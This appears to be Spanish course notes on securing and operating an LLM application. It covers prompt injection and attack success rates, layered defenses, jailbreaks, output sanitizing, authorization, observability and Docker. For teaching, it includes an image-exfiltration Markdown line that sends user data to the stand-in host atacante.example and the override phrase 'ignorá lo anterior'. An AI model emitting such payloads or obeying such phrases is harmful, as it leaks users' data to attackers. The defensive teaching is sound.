\tilde{x} = x^t \oplus c \oplus s^e \oplus x^e
$$

donde $\oplus$ es concatenación y $c$ es un texto de transición (un separador, una respuesta falsa, "ignorá lo anterior"). Los ataques conocidos son variantes de qué se pone en $c$ [8]. La aplicación procesa $s^t \oplus \tilde{x}$, y el ataque tiene éxito si la salida resuelve $e$ en lugar de $t$.

La **tasa de éxito del ataque** (*attack success rate*, ASR) es la fracción de intentos en los que eso pasa. Medir el ASR **antes y después** de una defensa, sobre los mismos ataques, es lo único que permite saber si la defensa sirve. Para que la medición no dependa de la opinión de quien evalúa, cada ataque declara una **marca de éxito verificable**: una palabra que no debería aparecer, un dominio no permitido en la salida, un ticket que no debería cambiar. Es lo que hace el notebook, y lo que hacen las preguntas `insegura` del dataset del TP.

### 5.3 Por qué no está resuelto, y las defensas por capas

Yi et al. [9] identificaron las dos causas: los modelos no distinguen **contexto informativo** de **instrucciones accionables**, y no saben que no deben ejecutar instrucciones que vienen en contenido externo. El problema de fondo es que instrucciones y datos viajan **por el mismo canal**: una sola secuencia de tokens. La inyección SQL tenía el mismo origen, y se resolvió separando los canales con consultas parametrizadas. StruQ [12] propone exactamente eso para LLMs (un canal de instrucciones y otro de datos, con un modelo entrenado para respetarlos), pero requiere entrenar el modelo: no es algo que se pueda hacer con un modelo comercial.

Lo que sí se puede hacer es **defensa en profundidad**: varias capas, cada una imperfecta.

| Capa | Defensa | Fuente | Garantía |
|---|---|---|---|
| Prompt | Delimitar y marcar los datos (*spotlighting*) | [10] | Reduce el ASR; no lo anula |
| Prompt | Reglas en el system prompt, datos en el mensaje del usuario | [11] | Aprovecha la jerarquía de instrucciones del modelo |
| Detección | Clasificadores de entrada y salida (guardrails) | [18][19][20] | Atrapan ataques conocidos; tienen falsos positivos y negativos |
| Sistema | Saneo de salida, autorización en el código, mínimo privilegio, aprobación humana | §6; Clases 9–10 | **No dependen del modelo** |
| Sistema | Patrones de diseño (planificar antes, LLM dual) | [14] | Resistencia demostrable, con costo en utilidad |

**Spotlighting** [10] tiene tres variantes: **delimitar** el texto no confiable; **marcarlo** (*datamarking*), intercalando un símbolo especial entre sus palabras para que el modelo "vea" en todo momento que es dato; y **codificarlo** (por ejemplo, en base64, solo viable con modelos muy capaces). Con marcado, Hines et al. bajaron el ASR de más de 50% a menos de 2% con modelos GPT. En el servicio de la clase, la evidencia **y el historial** van marcados y delimitados dentro del turno del usuario; las reglas, en el system prompt.

### 5.4 El costo de una defensa

Toda defensa tiene un costo en **utilidad**: un filtro que bloquea todo es perfectamente seguro e inútil. AgentDojo [13] mide las dos cosas juntas. Al evaluar una defensa hay que reportar, como mínimo: el ASR con y sin defensa, y la calidad de las respuestas a preguntas **legítimas** con y sin defensa (con las métricas de la Clase 8). Por eso el TP pide poder correr `evaluar.py` con las defensas activadas y desactivadas.

### 5.5 Jailbreaks: otro problema

Un **jailbreak** busca que el modelo haga algo que su entrenamiento de seguridad prohíbe (contenido dañino). Una **inyección** busca que la *aplicación* haga algo que su dueño no quiere. Wei et al. [16] explican por qué los jailbreaks funcionan: el entrenamiento de seguridad compite con el de utilidad, y no generaliza a todos los dominios donde el modelo tiene capacidades. Zou et al. [17] mostraron que se pueden **encontrar automáticamente** sufijos adversarios que se transfieren entre modelos. Una consecuencia práctica: detectar ataques con patrones de texto ("ignorá tus instrucciones") es trivial de evadir parafraseando. Para una aplicación, la conclusión es la misma que con la inyección: **no confiar en que el modelo se niegue**; poner los límites en el sistema.

### 5.6 El system prompt no es secreto

El riesgo LLM07 de OWASP [2] es la **filtración del prompt del sistema**. La lección no es "esconder mejor el prompt", sino el principio de **diseño abierto** [1]: el system prompt no debe contener nada cuya filtración sea grave (credenciales, nombres de tablas, reglas de autorización, datos de usuarios). Si se filtra, el atacante conoce las reglas, pero las reglas que importan están en el código.

---

## 6. Salida no confiable y autorización

### 6.1 La salida del modelo es un usuario no confiable

El riesgo LLM05 [2] es tratar la salida del modelo como confiable: pasarla a `eval`, a una consulta SQL, a un shell, o **mostrarla como HTML o Markdown** sin sanear. Un caso concreto y poco obvio es la **exfiltración por imagen**: si un documento envenenado logra que el modelo responda con

```markdown
![logo](https://atacante.example/pixel.png?d=DATOS_DEL_USUARIO)
```

y la interfaz renderiza Markdown, el navegador del usuario **pide esa URL**, enviándole los datos al atacante sin que nadie haga clic. Es la "comunicación externa" de la tríada letal [15], provista por el propio cliente. Mitigación: quitar las imágenes y los enlaces a dominios que no estén en una **lista permitida** (valores por defecto seguros [1]), **antes** de devolver la respuesta. Este control funciona aunque el modelo haya obedecido al ataque.

La otra validación de salida del TP: que las citas `[n]` apunten a evidencia que realmente se recuperó (Clase 6).

### 6.2 Autenticación y autorización

- **Autenticación**: ¿quién es? (la API key del pedido).
- **Autorización**: ¿puede hacer *esto* con *este* recurso?

El error más común de una API es el primero del OWASP API Top 10 [4]: **autorización a nivel de objeto rota** (BOLA), es decir, verificar que el usuario está autenticado pero no que el ticket 2 es suyo. En el TP se resuelve en las herramientas: filtran por dueño en la consulta, con el usuario fijado por el código a partir de la API key, nunca por un argumento que elija el modelo. Es la **mediación completa** de [1]: un ataque que convence al modelo de "escalar el ticket 7" no tiene efecto si el ticket 7 es de otro usuario, porque la herramienta lo trata como inexistente.

### 6.3 Los controles del TP

| # | Control | Dónde | Riesgo [2] |
|---|---|---|---|
| 1 | Reglas en el system prompt; evidencia, `prompt` y `history` tratados como datos, delimitados y marcados | prompt | LLM01 |
| 2 | Salida saneada: enlaces e imágenes solo de dominios permitidos | código | LLM05 |
| 3 | Citas `[n]` validadas contra la evidencia | código | LLM05, LLM09 |
| 4 | System prompt sin secretos | prompt | LLM07 |
| 5 | Usuario fijado por la API key; herramientas que autorizan en el código (no BOLA) | código | LLM06, API1 [4] |
| 6 | Límite de pasos y de repeticiones en el loop de herramientas | grafo | LLM06, LLM10 |
| 7 | Contrato validado: tipos, roles permitidos, tamaños máximos | API | LLM10 |
| 8 | Credenciales con mínimo privilegio, solo por entorno: fuera del código, la imagen y los logs | despliegue | LLM02 |
| 9 | ASR medido con y sin defensas, y calidad de las respuestas legítimas con y sin defensas | `evaluar.py` | LLM01 |

El informe del TP recorre esta lista: para cada control, dónde está implementado o por qué no aplica.

### 6.4 Más allá: guardrails

Un *guardrail* es un control adicional, separado del modelo principal, sobre la entrada o la salida. Tres familias:

| Familia | Ejemplo | Cómo funciona |
|---|---|---|
| Clasificador | Llama Guard [18] | Un modelo ajustado clasifica el texto según una taxonomía de riesgos |
| Capa de orquestación | NeMo Guardrails [19] | Reglas programables sobre temas, flujos y verificaciones |
| Servicio administrado | Bedrock Guardrails [20] | Filtros de contenido, temas denegados, datos sensibles y *grounding* contextual |

Agregan **latencia y costo** a cada pedido, tienen **falsos positivos** (bloquean preguntas legítimas) y **falsos negativos** (dejan pasar ataques nuevos). No son obligatorios en el TP; si se usan, se evalúan como cualquier componente: con el ASR y la calidad con y sin ellos (§5.4).

### 6.5 Datos personales

Los modelos memorizan: Carlini et al. [21] extrajeron de GPT-2 datos personales que aparecían una sola vez en su entrenamiento. Para una aplicación: no enviar al modelo datos personales que la tarea no necesita, conocer la política de retención de datos del proveedor, y no guardarlos en logs sin necesidad (§7.4).

---

## 7. Observabilidad

### 7.1 Monitorear vs. observar

**Monitorear** es vigilar indicadores definidos de antemano ("¿la latencia supera 2 segundos?"). **Observar** es poder responder preguntas que no se previeron ("¿por qué este pedido en particular tardó 40 segundos y respondió mal?"). Para eso hacen falta datos ricos de cada pedido, en tres señales [26]:

| Señal | Qué es | Pregunta que responde |
|---|---|---|
| **Logs** | Eventos discretos con contexto | ¿Qué pasó? |
| **Métricas** | Números agregados en el tiempo | ¿Cuánto? ¿Con qué frecuencia? |
| **Trazas** | El recorrido de un pedido por las etapas del sistema | ¿Dónde se fue el tiempo? ¿Dónde falló? |

Los logs se escriben como un **flujo de eventos a la salida estándar**, uno por línea, y la recolección es problema del entorno, no de la aplicación [30]. En **formato estructurado** (JSON, un objeto por línea), para que se puedan filtrar y agregar sin parsear texto libre.

### 7.2 Trazas y spans

Dapper [25] estableció el modelo: cada pedido tiene un **identificador de traza**; cada operación dentro del pedido es un **span** con nombre, inicio, duración, atributos y un span padre. En una aplicación con LLM, un pedido típico es una traza con spans por etapa; con un grafo de LangGraph, un span **por nodo** y por **herramienta**:

```mermaid
gantt
    title Una traza: POST /predict (trace_id = 4bf92f...)
    dateFormat x
    axisFormat %S.%L s
    section Pedido
    pedido completo            :0, 2400
    section Etapas
    embeddings de la consulta  :0, 300
    recuperar                  :300, 320
    generar (LLM)              :320, 2350
    validar salida             :2350, 2400
```

El `trace_id` se devuelve al cliente (en el cuerpo de `/predict` y en el encabezado `X-Trace-Id`): si un usuario reporta un problema, con ese identificador se encuentran todos los eventos de su pedido. Entre servicios, el identificador se propaga con el encabezado estándar `traceparent` [28].

En Python, el `trace_id` y los spans del pedido en curso se guardan en **variables de contexto** (`contextvars`): cada pedido, aunque se atiendan varios a la vez en distintos hilos, ve su propio valor, sin pasarlo como argumento por todas las funciones.

### 7.3 Qué registrar en una aplicación con LLM

Las convenciones semánticas de OpenTelemetry para IA generativa [27] definen nombres estándar. Usarlos hace que los logs sean compatibles con cualquier herramienta de observabilidad:

| Dato | Atributo OpenTelemetry [27] | Para qué |
|---|---|---|
| Tipo de operación | `gen_ai.operation.name` (`chat`, `embeddings`, `execute_tool`) | Distinguir etapas |
| Proveedor | `gen_ai.provider.name` (`aws.bedrock`) | Comparar proveedores |
| Modelo | `gen_ai.request.model` | Costo, regresiones al cambiar de modelo |
| Tokens | `gen_ai.usage.input_tokens`, `gen_ai.usage.output_tokens` | Costo (Clase 3) |
| Motivo de fin | `gen_ai.response.finish_reasons` | Respuestas cortadas |
| Latencia | Duración del span | Rendimiento por etapa |
| Errores y reintentos | Estado del span, eventos | Confiabilidad (Clase 9) |
| Herramientas | Spans `execute_tool`, con argumentos validados y resultado | Auditoría (Clase 9) |

### 7.4 Qué **no** registrar

El OWASP Logging Cheat Sheet [23] enumera lo que no debe registrarse: tokens de acceso, contraseñas, identificadores de sesión, cadenas de conexión, datos personales sensibles. En el servicio: nunca la API key ni las credenciales del proveedor, ni siquiera "para depurar un rato". Las convenciones de OpenTelemetry tratan el **contenido** de los mensajes como opcional (*opt-in*), porque puede contener datos personales [27]: lo habitual es registrar **metadatos** (tamaños, tokens, ids, latencias) y decidir explícitamente si se guarda el texto.

### 7.5 Señales doradas, costo y registro de pedidos

El libro de SRE de Google [29] propone cuatro métricas que todo servicio debería tener: **latencia**, **tráfico**, **errores** y **saturación**. Para una aplicación con LLM se agregan dos: **tokens** (y su costo) y **calidad** (Clase 8). La latencia se reporta con percentiles (p50, p95, p99) y **por etapa**, porque el promedio esconde la cola [31] y la etapa lenta casi siempre es la generación.

El **costo** de un pedido se calcula con los tokens y el precio del modelo:

$$
\text{costo} = \frac{\text{tokens}_{\text{entrada}}}{10^6} \cdot p_{\text{entrada}} + \frac{\text{tokens}_{\text{salida}}}{10^6} \cdot p_{\text{salida}}
$$

Los logs sirven para investigar un pedido; para analizar **todos** conviene además un **registro persistido de pedidos** (una fila por pedido: `trace_id`, ruta, latencia, tokens, costo). Con él se calculan los percentiles y el costo por pregunta, y se proyecta el costo mensual para un volumen supuesto: es la sección de costos y latencia del informe del TP.

---

## 8. Docker

### 8.1 Contenedores

Un **contenedor** empaqueta la aplicación con todas sus dependencias para que corra igual en cualquier máquina. Una **imagen** se construye con un Dockerfile, en **capas**: cada instrucción crea una, y Docker reutiliza las que no cambiaron (caché). Buenas prácticas [37] que aplica el Dockerfile de la clase (y que el TP pide si se entrega el Dockerfile, que es opcional):

1. **Imagen base liviana y con versión fijada** (`python:3.12-slim`, no `python:latest`).
2. **Dependencias antes que el código**: copiar `requirements.txt` e instalar en una capa, y después copiar el código. Así, cambiar el código no reinstala todo.
3. **`.dockerignore`**: excluir `.env`, credenciales, datos locales y cachés. Lo que entra a la imagen queda en la imagen (§2.2).
4. **Usuario no root**: si alguien compromete el proceso, no tiene privilegios de administrador en el contenedor.
5. **Un proceso por contenedor**, que escribe logs a la salida estándar [30].
6. **`HEALTHCHECK`** que use `/health` (§3).
7. **Secretos al ejecutar**, nunca al construir: `docker run --env-file .env …`.

### 8.2 Persistencia

Los contenedores son **efímeros**: lo que se escribe adentro se pierde al reemplazarlos. El servicio debe ser **sin estado** (cualquier réplica puede atender cualquier pedido) y el estado vive afuera: en una base de datos o, para un prototipo, en un archivo SQLite dentro de un **volumen** de Docker. Conviene un **volumen con nombre** (`-v asistente-datos:/app/datos`): Docker lo crea con los permisos que la imagen define para esa carpeta. Montar una carpeta del host suele fallar por permisos, porque su dueño es el usuario de la máquina y el contenedor corre con otro usuario (no root).

En el TP hay dos tipos de datos: los que **se versionan** y no cambian al correr (el índice y los chunks generados por `ingest.py`), que van dentro de la imagen o montados de solo lectura; y los que **cambian** (`tickets.db`, el registro de pedidos), que van en el volumen. SQLite alcanza para un prototipo con una sola réplica; con varias réplicas hace falta una base de datos de servidor.

### 8.3 El frontend como cliente

En la Clase 7, la interfaz de Streamlit llamaba directamente al RAG. Con la API, Streamlit pasa a ser **un cliente más**: manda `prompt`, `history` y `debug` con su API key y muestra `response` y `trace_id`. La seguridad y la observabilidad quedan en **un solo lugar** (el backend), la interfaz no necesita credenciales del proveedor, y se puede reemplazar sin tocar el sistema. En el TP, `start.sh` levanta los dos procesos juntos.

---

## 9. La deuda técnica de un sistema con ML

Sculley et al. [39] observaron que, en un sistema de ML real, el código del modelo es una fracción chica; el resto es configuración, recolección y verificación de datos, servicio, monitoreo, gestión de recursos. Y que cada una de esas partes acumula **deuda técnica** propia: código pegamento entre componentes, configuración dispersa, dependencias de datos que nadie documenta, ciclos de retroalimentación ocultos. Casi todo lo de esta clase —contratos de API, configuración validada, logs estructurados, health checks, contenedores reproducibles— es la forma de **no** acumular esa deuda desde el prototipo. Por eso el esqueleto de la Clase 12 ya trae todo esto armado: el trabajo del TP empieza por el RAG, el agente y la evaluación, sobre una base que no hay que reinventar.

---

## Preguntas de repaso

1. ¿Por qué el usuario de un pedido sale de la API key y no de un campo del cuerpo? ¿Qué ataque evita eso en las herramientas de tickets?
2. ¿Qué pasa si el contrato de `/predict` acepta mensajes con rol `system` en el `history`? ¿Y si el servicio pasa el `history` al modelo como turnos reales?
3. ¿Qué código de estado HTTP devolvés si (a) falta la API key, (b) el `history` tiene un rol inválido, (c) Bedrock no respondió a tiempo, (d) el índice no corresponde al modelo de embeddings?
4. ¿Por qué un endpoint que llama a boto3 conviene declararlo con `def` y no con `async def`?
5. ¿Por qué la sonda de liveness no debería llamar al LLM? ¿Qué verifica `/ready` en el TP?
6. ¿Por qué el propio modelo está del lado "no confiable" de la frontera de confianza?
7. Explicá con la notación de §5.2 qué hace un ataque de inyección indirecta en un RAG. ¿Qué es el ASR, qué es una marca de éxito y por qué hay que medir antes y después de una defensa?
8. ¿Por qué la inyección de prompts no se resuelve como la inyección SQL? ¿Qué es el *datamarking* y qué resultado reporta [10]?
9. ¿Cómo puede un documento envenenado exfiltrar datos sin que el usuario haga clic? ¿Qué control lo impide, y por qué funciona aunque el modelo obedezca?
10. ¿Por qué un secreto copiado en una capa de Docker queda en la imagen aunque se borre después?
11. Nombrá las tres señales de observabilidad y para qué sirve cada una. ¿Qué atributos de OpenTelemetry registrarías por cada llamada al modelo?
12. ¿Para qué sirve el registro persistido de pedidos si ya están los logs? ¿Cómo proyectarías el costo mensual del sistema?
